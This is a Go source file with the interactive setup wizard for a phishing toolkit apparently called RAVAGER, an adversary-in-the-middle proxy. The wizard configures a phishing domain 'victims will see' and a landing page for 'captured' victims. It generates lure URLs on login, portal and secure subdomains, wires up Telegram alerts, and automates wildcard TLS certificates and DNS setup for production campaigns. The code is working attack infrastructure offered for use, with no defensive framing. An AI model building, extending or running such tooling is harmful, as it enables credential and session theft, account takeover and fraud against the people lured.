// ── dashboard/wizard.go ──────────────────────────────────────
package dashboard

import (
	"bufio"
	"fmt"
	"html"
	"io"
	"log"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"time"

	"ravager/proxy"
)

var (
	setupDomainRE = regexp.MustCompile(`^[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?(\.[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?)+$`)
	setupSubs     = []string{"login", "portal", "secure"}
)

// RunSetup walks an operator through the only questions a fresh install has:
// which domain hosts the lure, where a completed capture lands, whether Telegram
// should shout about it, and whether sign-in needs a second factor. Everything
// else — credentials, session key, a campaign, working lures — is generated.
//
// It writes settings.json, registers the campaign, creates the lures, and prints
// a summary the operator can copy off the terminal. Re-running it is safe.
func (s *Server) RunSetup(in io.Reader, out io.Writer, phishletName, dashURL, presetDomain, presetMode string) error {
	t := newTerm(out)
	sc := bufio.NewScanner(in)
	sc.Buffer(make([]byte, 0, 4096), 1<<20)

	line := func() string {
		if !sc.Scan() {
			return ""
		}
		return strings.TrimSpace(sc.Text())
	}
	ask := func(label, def string) string {
		if def != "" {
			fmt.Fprintf(out, "\n  %s %s: ", t.paint(ansiWhite+ansiBold, label), t.paint(ansiGray, "["+def+"]"))
		} else {
			fmt.Fprintf(out, "\n  %s: ", t.paint(ansiWhite+ansiBold, label))
		}
		v := line()
		if v == "" {
			return def
		}
		return v
	}
	yes := func(label string, def bool) bool {
		hint := "y/N"
		if def {
			hint = "Y/n"
		}
		fmt.Fprintf(out, "\n  %s %s: ", t.paint(ansiWhite+ansiBold, label), t.paint(ansiGray, "["+hint+"]"))
		switch strings.ToLower(line()) {
		case "":
			return def
		case "y", "yes":
			return true
		}
		return false
	}

	fmt.Fprint(out, "\n")
	t.printf("  %s\n", t.paint(ansiBlood+ansiBold, "── OPERATION SETUP ─────────────────────────────────────────"))
	t.printf("  %s\n", t.paint(ansiGray, "Four questions, then it is live. Press Enter to accept a default."))
	t.sleep(250 * time.Millisecond)

	// ── 0. mode ──
	// Localhost/lab runs on the .test.local domain with a locally trusted cert;
	// VPS/RDP is the production path with a public domain and Let's Encrypt.
	mode := "vps"
	if presetMode == "local" || presetMode == "vps" {
		mode = presetMode
	} else if presetDomain != "" {
		if isLocalDomain(presetDomain) {
			mode = "local"
		}
	} else {
		for {
			fmt.Fprintf(out, "\n  %s\n  %s: ", t.paint(ansiWhite+ansiBold, "Where is RAVAGER running?"), t.paint(ansiGray, "[1] localhost/lab   [2] VPS / RDP (production)"))
			switch strings.ToLower(line()) {
			case "1", "local", "localhost", "lab":
				mode = "local"
			case "2", "vps", "rdp", "production", "prod", "":
				mode = "vps"
			default:
				t.printf("\n  %s\n", t.paint(ansiYellow, "Enter 1 for localhost/lab or 2 for VPS/RDP."))
				continue
			}
			break
		}
	}
	if mode == "local" {
		t.printf("\n  %s\n", t.paint(ansiCyan, "Localhost mode: domain test.local, locally trusted certificate, hosts file."))
	} else {
		t.printf("\n  %s\n", t.paint(ansiCyan, "Production mode: public domain, DNS records, Let's Encrypt certificate."))
	}

	// ── 1. domain ──
	var domain string
	defDomain := ""
	if presetDomain != "" {
		defDomain = presetDomain
	} else if mode == "local" {
		defDomain = "test.local"
	} else if c, ok := s.mgr.Campaigns().Get(phishletName); ok {
		defDomain = c.Domain
	}
	for {
		domain = strings.ToLower(strings.TrimSpace(ask("Phishing domain (the name victims will see):", defDomain)))
		domain = strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(domain, "https://"), "http://"), "/")
		if i := strings.IndexByte(domain, '/'); i >= 0 {
			domain = domain[:i]
		}
		if setupDomainRE.MatchString(domain) {
			break
		}
		t.printf("\n  %s\n", t.paint(ansiYellow, "That is not a domain. Use something like secure-login.example.com"))
	}
	defDomain = domain

	// ── 1a. Cloudflare API token for the phishing zone ──
	// The token is written to /root/.secrets/cf-<domain>.ini so the certificate
	// helper can issue the wildcard via DNS-01 (a wildcard cannot be validated
	// by HTTP-01). Blank = no DNS-01: the installer falls back to --standalone.
	cfPhish := strings.TrimSpace(ask("Cloudflare API token for "+domain+" (Zone:DNS:Edit; Enter to skip):", ""))
	if cfPhish != "" {
		if err := writeCloudflareToken(domain, cfPhish); err != nil {
			t.printf("\n  %s %v\n", t.paint(ansiYellow, "Could not write the token file:"), err)
		} else {
			t.printf("\n  %s\n", t.paint(ansiGreen, "Token saved for "+domain+" (DNS-01 wildcard enabled)."))
		}
	}

	// ── 1b. dashboard domain ──
	// The phish domain is what victims see. The panel can live on a different
	// name that is already pointed at this box; blank keeps them the same.
	dashDomain := strings.TrimSpace(s.settings.DashboardDomain)
	if dashDomain == "" {
		dashDomain = domain
	}
	for {
		v := strings.ToLower(strings.TrimSpace(ask("Dashboard domain (the name you reach the panel on, blank = "+domain+"):", dashDomain)))
		v = strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(v, "https://"), "http://"), "/")
		if i := strings.IndexByte(v, '/'); i >= 0 {
			v = v[:i]
		}
		if v == "" {
			v = domain
		}
		if setupDomainRE.MatchString(v) {
			dashDomain = v
			break
		}
		t.printf("\n  %s\n", t.paint(ansiYellow, "That is not a domain. Use something like panel.example.com"))
	}
	s.settings.DashboardDomain = dashDomain
	// ── 1c. Cloudflare API token for the dashboard zone (if it is a different
	// zone from the phishing domain) ──
	if mode != "local" && dashDomain != "" && !strings.EqualFold(dashDomain, domain) && !sameZone(dashDomain, domain) {
		cfDash := strings.TrimSpace(ask("Cloudflare API token for "+dashDomain+" (Zone:DNS:Edit; Enter to skip):", ""))
		if cfDash != "" {
			if err := writeCloudflareToken(dashDomain, cfDash); err != nil {
				t.printf("\n  %s %v\n", t.paint(ansiYellow, "Could not write the token file:"), err)
			} else {
				t.printf("\n  %s\n", t.paint(ansiGreen, "Token saved for "+dashDomain+" (DNS-01 wildcard enabled)."))
			}
		}
	}
	// An installer may pass a template URL before the domain is known.
	if strings.Contains(dashURL, "<domain>") {
		dashURL = strings.ReplaceAll(dashURL, "<domain>", dashDomain)
	}

	// ── 2. landing page ──
	p := s.phishletFor(phishletName)
	defLanding := ""
	if p != nil {
		defLanding = p.DefaultRedirect()
	}
	var landing string
	for {
		landing = ask("Where a captured victim lands (blank = default):", "")
		if landing == "" {
			break
		}
		if u, err := url.Parse(landing); err == nil && u.Host != "" && (u.Scheme == "http" || u.Scheme == "https") {
			break
		}
		t.printf("\n  %s\n", t.paint(ansiYellow, "Needs an absolute http:// or https:// URL. Enter to use the default."))
	}

	// ── 3. telegram ──
	t.printf("\n  %s\n", t.paint(ansiCyan, "Telegram alerts. Create a bot with @BotFather, then send it a"))
	t.printf("  %s\n", t.paint(ansiCyan, "message and read the chat id from @userinfobot. Enter to skip."))
	token := strings.TrimSpace(ask("Bot token:", s.settings.TelegramToken))
	chat := ""
	if token != "" {
		chat = strings.TrimSpace(ask("Chat id:", s.settings.TelegramChat))
		if chat != "" {
			tg := proxy.NewTelegramClient(token, chat)
			var sendErr error
			_ = t.spin("sending a test message to Telegram", func() error {
				sendErr = tg.SendText(proxy.FmtTest())
				return sendErr
			})
			if sendErr != nil {
				t.printf("\n  %s %v\n  %s\n", t.paint(ansiYellow, "Telegram rejected that:"), sendErr, t.paint(ansiYellow, "Alerts stay off until it is fixed in Settings."))
				token, chat = "", ""
			} else {
				t.printf("\n  %s\n", t.paint(ansiGreen, "Test message sent."))
			}
		} else {
			t.printf("\n  %s\n", t.paint(ansiYellow, "No chat id, so alerts are off."))
			token = ""
		}
	}

	// ── 4. two-factor ──
	// The challenge is delivered through the same Telegram client, which reads
	// the credentials off the settings struct, so they are stored before the
	// code is sent rather than after the whole wizard finishes.
	s.settings.TelegramToken = token
	s.settings.TelegramChat = chat

	twoFactor := false
	if token != "" && chat != "" {
		if yes("Require a Telegram code at dashboard sign-in?", s.settings.TwoFactor) {
			tokenID, err := s.startChallenge(s.settings.AdminUser)
			if err != nil {
				t.printf("\n  %s %v\n", t.paint(ansiYellow, "Could not send a code:"), err)
			} else {
				for attempt := 0; attempt < 3; attempt++ {
					entered := ask("Enter the six digit code from Telegram:", "")
					s.tfaMu.Lock()
					want := s.challengeCode
					s.tfaMu.Unlock()
					if entered != "" && entered == want {
						twoFactor = true
						break
					}
					t.printf("\n  %s\n", t.paint(ansiYellow, "Wrong code."))
				}
				s.tfaMu.Lock()
				delete(s.challenges, tokenID)
				s.challengeCode, s.challengeExp = "", time.Time{}
				s.tfaMu.Unlock()
				if !twoFactor {
					t.printf("\n  %s\n", t.paint(ansiYellow, "No match, so two-factor stays off."))
				}
			}
		}
	}

	// ── apply settings ──
	s.settings.TelegramToken = token
	s.settings.TelegramChat = chat
	s.settings.TwoFactor = twoFactor
	s.settings.SetupComplete = true
	if err := s.persistSettings(); err != nil {
		return fmt.Errorf("write settings.json: %w", err)
	}

	// ── campaign ──
	if err := s.mgr.AddCampaign(phishletName, domain, true); err != nil {
		return fmt.Errorf("register campaign: %w", err)
	}
	if err := s.setLandingPage(phishletName, landing); err != nil {
		return fmt.Errorf("set landing page: %w", err)
	}
	if err := s.mgr.Build(); err != nil {
		return fmt.Errorf("load campaign: %w", err)
	}

	// ── lures ──
	t.printf("\n  %s\n", t.paint(ansiGray, "Creating lures..."))
	landingHost := s.landingFor(phishletName)
	subs := make([]string, 0, 3)
	if p != nil {
		for _, h := range p.ProxyHosts {
			if h.IsLanding || h.PhishSub == "" {
				continue
			}
			subs = append(subs, h.PhishSub)
			if len(subs) == 2 {
				break
			}
		}
	}
	if len(subs) == 0 {
		subs = append(subs, setupSubs...)
	}
	type created struct{ path, host, url string }
	made := make([]created, 0, len(subs)+1)

	note := "auto-generated at setup"
	if l, err := s.lures.Add(phishletName, "", note); err == nil {
		made = append(made, created{path: l.Path, host: landingHost, url: httpsURL(landingHost, l.Path)})
	} else {
		fmt.Fprintf(out, "  lure on %s failed: %v\n", landingHost, err)
	}
	for _, sub := range subs {
		l, err := s.lures.AddWithSub(phishletName, sub, "", note)
		if err != nil {
			fmt.Fprintf(out, "  lure on %s.%s failed: %v\n", sub, domain, err)
			continue
		}
		host := sub + "." + domain
		made = append(made, created{path: l.Path, host: host, url: httpsURL(host, l.Path)})
	}

	// ── cloudflare ──
	var rep domainReport
	_ = t.spin("checking DNS and TLS for "+domain, func() error {
		rep = inspectDomain(domain)
		return nil
	})

	// ── summary ──
	fmt.Fprint(out, "\n")
	t.printf("  %s\n", t.paint(ansiGreen+ansiBold, "╔══════════════════════════════════════════════════════════╗"))
	t.printf("  %s\n", t.paint(ansiGreen+ansiBold, "║  READY                                                   ║"))
	t.printf("  %s\n", t.paint(ansiGreen+ansiBold, "╚══════════════════════════════════════════════════════════╝"))
	t.sleep(200 * time.Millisecond)
	kv := func(k, v string) {
		t.printf("  %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-11s", k)), t.paint(ansiWhite, v))
		t.sleep(90 * time.Millisecond)
	}
	kv("Dashboard", dashURL)
	if dashDomain != domain {
		kv("Panel host", dashDomain)
	}
	kv("Panel :8443", strings.TrimSuffix(dashURL, "/")+":8443  (fallback)")
	kv("By IP", "https://<server-ip>:8443  (cert warning)")
	kv("Username", s.settings.AdminUser)
	if s.generatedPass != "" {
		t.printf("  %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-11s", "Password")), t.paint(ansiYellow+ansiBold, s.generatedPass))
		t.printf("              %s\n", t.paint(ansiYellow, "^ generated now. Copy it. It is not shown again."))
		t.sleep(120 * time.Millisecond)
	} else {
		kv("Password", "unchanged (change it in Settings > Account)")
	}
	kv("Two-factor", onOff(twoFactor))
	kv("Telegram", onOff(token != "" && chat != ""))
	kv("Phishlet", phishletName)
	kv("Domain", domain)
	if landing == "" {
		kv("Landing", "default ("+defLanding+")")
	} else {
		kv("Landing", landing)
	}

	if mode == "local" {
		t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "Hosts file - add these lines (all -> 127.0.0.1):"))
		if runtime.GOOS == "windows" {
			t.printf("    %s\n", t.paint(ansiGray, "C:\\Windows\\System32\\drivers\\etc\\hosts"))
		} else {
			t.printf("    %s\n", t.paint(ansiGray, "/etc/hosts"))
		}
		if p != nil {
			for _, h := range p.ProxyHosts {
				t.printf("    %s\n", t.paint(ansiWhite, "127.0.0.1  "+h.PhishSub+"."+domain))
			}
		}
	} else {
		t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "DNS - point all of these at this server:"))
		if p != nil {
			subs := make([]string, 0, len(p.ProxyHosts))
			for _, h := range p.ProxyHosts {
				subs = append(subs, h.PhishSub+"."+domain)
			}
			for _, host := range subs {
				t.printf("    %s\n", t.paint(ansiWhite, host))
			}
		}
		t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "How to point them:"))
		t.printf("    %s\n", t.paint(ansiGray, "- Public server: add an A record for each host above -> this server's IP."))
		t.printf("      %s\n", t.paint(ansiGray, "A wildcard (*.yourdomain.com) covers them all if your provider allows it."))
		t.printf("    %s\n", t.paint(ansiGray, "- Cloudflare: use DNS-only (grey cloud) for the phish hosts, or SSL mode"))
		t.printf("      %s\n", t.paint(ansiGray, "Full (strict). \"Flexible\" breaks the proxy loop."))
		if runtime.GOOS == "windows" {
			t.printf("    %s\n", t.paint(ansiGray, "- Local PC / RDP only: skip DNS and add the hosts to"))
			t.printf("      %s\n", t.paint(ansiGray, "C:\\Windows\\System32\\drivers\\etc\\hosts  (one line per host: <IP> <host>)."))
		} else {
			t.printf("    %s\n", t.paint(ansiGray, "- Local box only: skip DNS and add the hosts to /etc/hosts"))
			t.printf("      %s\n", t.paint(ansiGray, "(one line per host: <IP> <host>)."))
		}
	}

	t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "Lures"))
	for _, m := range made {
		t.printf("    %s\n", t.paint(ansiWhite, m.url))
	}

	t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "Domain check"))
	t.printf("    %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-8s", "DNS")), t.paint(ansiWhite, orDash(strings.Join(rep.Resolved, ", "), rep.Error)))
	t.printf("    %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-8s", "Points")), t.paint(ansiWhite, yesNo(rep.PointsHere)))
	t.printf("    %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-8s", "TLS")), t.paint(ansiWhite, orDash(rep.Issuer, "no handshake")))
	if rep.Cloudflare {
		t.printf("    %s\n", t.paint(ansiYellow, "Cloudflare detected. Use DNS-only records for the phish hosts,"))
		t.printf("    %s\n", t.paint(ansiYellow, "or set SSL mode to Full (strict). \"Flexible\" breaks the proxy loop."))
	} else {
		t.printf("    %s %s\n", t.paint(ansiGray, fmt.Sprintf("%-8s", "Cloudflare")), t.paint(ansiGray, "not detected"))
	}
	if !rep.PointsHere || len(rep.Resolved) == 0 {
		t.printf("    %s\n", t.paint(ansiGray, "A fresh local install reports no DNS, no TLS and no Cloudflare here:"))
		t.printf("    %s\n", t.paint(ansiGray, "nothing is pointed at this box yet. That is expected until the records"))
		t.printf("    %s\n", t.paint(ansiGray, "above exist (or the hosts file is edited). The proxy still serves once"))
		t.printf("    %s\n", t.paint(ansiGray, "the host resolves to it and a certificate covers it."))
	}

	t.printf("\n  %s\n", t.paint(ansiCyan+ansiBold, "Next"))
	if mode == "local" {
		if runtime.GOOS == "windows" {
			t.printf("    %s\n", t.paint(ansiWhite, "1. Add the hosts lines above to the hosts file."))
			t.printf("    %s\n", t.paint(ansiWhite, "2. Certificate: the installer issues a locally trusted mkcert cert."))
			t.printf("    %s\n", t.paint(ansiWhite, "3. Restart:  Restart-Service RAVAGER"))
		} else {
			t.printf("    %s\n", t.paint(ansiWhite, "1. Add the hosts lines above to /etc/hosts."))
			t.printf("    %s\n", t.paint(ansiWhite, "2. Certificate: mkcert -install; mkcert -cert-file certs/fullchain.pem -key-file certs/privkey.pem "+domain+" \"*."+domain+"\""))
			t.printf("    %s\n", t.paint(ansiWhite, "3. Restart:  systemctl restart ravager"))
		}
	} else {
		t.printf("    %s\n", t.paint(ansiWhite, "1. Point the DNS records above at this box."))
		if runtime.GOOS == "windows" {
			t.printf("    %s\n", t.paint(ansiWhite, "2. Certificate: the installer issues a Let's Encrypt cert via certbot."))
			t.printf("    %s\n", t.paint(ansiWhite, "3. Restart:  Restart-Service RAVAGER"))
		} else {
			t.printf("    %s\n", t.paint(ansiWhite, "2. Certificate: the installer issues the Let's Encrypt wildcard (DNS-01) for "+domain))
			t.printf("    %s\n", t.paint(ansiWhite, "3. Restart:  systemctl restart ravager"))
		}
	}
	t.printf("\n  %s\n\n", t.paint(ansiGreen, "Everything above is live in the dashboard already."))

	// The operator should not have to hunt the terminal for the password later.
	// Send the finished details to the same Telegram chat that just received the
	// test message.
	if token != "" && chat != "" {
		tg := proxy.NewTelegramClient(token, chat)
		var b strings.Builder
		b.WriteString("<b>RAVAGER — SETUP COMPLETE</b>\n\n")
		b.WriteString("<b>Dashboard</b>  " + html.EscapeString(dashURL) + "\n")
		if dashDomain != domain {
			b.WriteString("<b>Panel host</b>  " + html.EscapeString(dashDomain) + "\n")
		}
		b.WriteString("<b>Username</b>  " + html.EscapeString(s.settings.AdminUser) + "\n")
		if s.generatedPass != "" {
			b.WriteString("<b>Password</b>  <code>" + html.EscapeString(s.generatedPass) + "</code>\n")
		} else {
			b.WriteString("<b>Password</b>  unchanged\n")
		}
		b.WriteString("<b>Two-factor</b>  " + onOff(twoFactor) + "\n")
		b.WriteString("<b>Phishlet</b>  " + html.EscapeString(phishletName) + "\n")
		b.WriteString("<b>Phish domain</b>  " + html.EscapeString(domain) + "\n")
		b.WriteString("<b>Lures</b>  " + fmt.Sprintf("%d", len(made)) + "\n")
		if rep.TLS {
			b.WriteString("<b>TLS</b>  active (" + html.EscapeString(orDash(rep.Issuer, "issued")) + ")\n")
		} else {
			b.WriteString("<b>TLS</b>  pending\n")
		}
		_ = tg.SendText(b.String())
	}

	log.Printf("[RAVAGER] setup complete: domain=%s phishlet=%s lures=%d two_factor=%v", domain, phishletName, len(made), twoFactor)
	return nil
}

func httpsURL(host, p string) string {
	if host == "" {
		return ""
	}
	return "https://" + host + p
}

// isLocalDomain reports whether a domain is a lab/localhost name that gets a
// locally trusted certificate instead of Let's Encrypt.
func isLocalDomain(d string) bool {
	d = strings.ToLower(strings.TrimSpace(d))
	for _, suf := range []string{".local", ".localhost", ".test", ".lan", ".internal"} {
		if strings.HasSuffix(d, suf) {
			return true
		}
	}
	if d == "localhost" {
		return true
	}
	// bare IPv4
	parts := strings.Split(d, ".")
	if len(parts) == 4 {
		allNum := true
		for _, p := range parts {
			if p == "" {
				allNum = false
				break
			}
			for _, r := range p {
				if r < '0' || r > '9' {
					allNum = false
					break
				}
			}
		}
		if allNum {
			return true
		}
	}
	return false
}

func onOff(v bool) string {
	if v {
		return "on"
	}
	return "off"
}

func yesNo(v bool) string {
	if v {
		return "yes"
	}
	return "no"
}

func orDash(v, fallback string) string {
	if strings.TrimSpace(v) != "" {
		return v
	}
	if strings.TrimSpace(fallback) != "" {
		return fallback
	}
	return "-"
}

// sameZone reports whether two hostnames share the same registrable domain
// (last two labels), i.e. one Cloudflare zone/token covers both.
func sameZone(a, b string) bool {
	za, zb := zoneOf(a), zoneOf(b)
	return za != "" && strings.EqualFold(za, zb)
}

func zoneOf(h string) string {
	h = strings.ToLower(strings.TrimSpace(strings.TrimSuffix(h, ".")))
	parts := strings.Split(h, ".")
	if len(parts) < 2 {
		return h
	}
	return strings.Join(parts[len(parts)-2:], ".")
}

// writeCloudflareToken stores one Cloudflare DNS-01 token in
// /root/.secrets/cf-<label>.ini (0600). The certificate helper reads every
// cf-*.ini and probes the Cloudflare API to find which zone each token owns.
func writeCloudflareToken(domain, token string) error {
	dir := "/root/.secrets"
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return err
	}
	name := strings.ToLower(strings.TrimSpace(domain))
	name = strings.NewReplacer(".", "-", "/", "-", " ", "").Replace(name)
	path := filepath.Join(dir, "cf-"+name+".ini")
	body := "dns_cloudflare_api_token = " + strings.TrimSpace(token) + "\n"
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		return err
	}
	os.Chmod(path, 0o600)
	return nil
}
